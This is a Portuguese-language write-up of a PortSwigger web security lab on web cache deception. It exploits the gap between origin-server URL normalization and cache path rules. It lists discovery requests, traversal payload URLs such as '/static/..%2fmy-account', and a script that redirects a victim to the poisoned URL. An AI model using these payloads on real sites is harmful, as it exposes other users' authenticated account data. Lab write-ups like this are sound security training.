# Lab 03 — Exploiting Origin Server Normalization for Web Cache Deception

**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/web-cache-deception/lab-wcd-exploiting-origin-server-normalization  
**Categoria:** Web Cache Deception

## Objetivo

Explorar o fato de que o servidor de origem normaliza URLs com path traversal, mas o cache não, para fazer o cache armazenar a resposta autenticada de `/my-account` usando uma URL que aparenta ser um arquivo estático.

## Vulnerabilidade

O servidor de origem normaliza URLs (ex.: `/static/..%2fmy-account` → `/my-account`), retornando os dados sensíveis. O cache não realiza essa normalização — ele vê `/static/..%2fmy-account` como um caminho dentro de `/static/`, aplica sua regra de cache para esse diretório e armazena a resposta autenticada.

## Passos para resolver

1. Faça login com `wiener:peter`
2. Teste path traversal normalizado: acesse `/my-account/..%2fmy-account`
   - Se o servidor normalizar, a resposta será idêntica à de `/my-account`
3. Identifique diretórios com regra de cache ativa:
   - `GET /static/test.js` → observe `X-Cache: miss` + `Cache-Control: max-age=...`
   - `GET /resources/test.js` → idem
4. Combine path traversal com diretório cacheável:
   - `GET /static/..%2fmy-account`
   - O cache vê `/static/..%2fmy-account` → aplica regra de `/static/` → faz cache
   - O servidor normaliza para `/my-account` → retorna dados sensíveis autenticados
5. Confirme via `X-Cache: hit` na segunda requisição
6. Entregue a URL manipulada para a vítima e acesse o cache

## Payload / Arquivo malicioso

URL maliciosa que combina diretório cacheável com path traversal:

```
/static/..%2fmy-account
```

Ou:

```
/resources/..%2fmy-account
```

Técnica de descoberta de diretórios com cache:

```
# Verificar quais diretórios têm regra de cache
GET /static/test.js → X-Cache: miss, Cache-Control: max-age=...
GET /resources/test.js → X-Cache: miss, Cache-Control: max-age=...

# Combinar com path traversal
GET /static/..%2fmy-account → se servidor normaliza, retorna /my-account
                             → se cache usa regra de /static/, faz cache da resposta
```

Exploit para entregar à vítima:

```html
<script>location='/static/..%2fmy-account'</script>
```

## Por que funciona

O servidor de origem normaliza o path traversal `..%2f` (decodifica e resolve) chegando em `/my-account` e retornando os dados da conta autenticada. O cache, sem normalizar, vê o caminho literal `/static/..%2fmy-account`, identifica que começa com `/static/` — um prefixo que sua regra manda cachear — e armazena a resposta sensível. A discrepância entre o que o cache e o servidor enxergam é o núcleo da exploração.
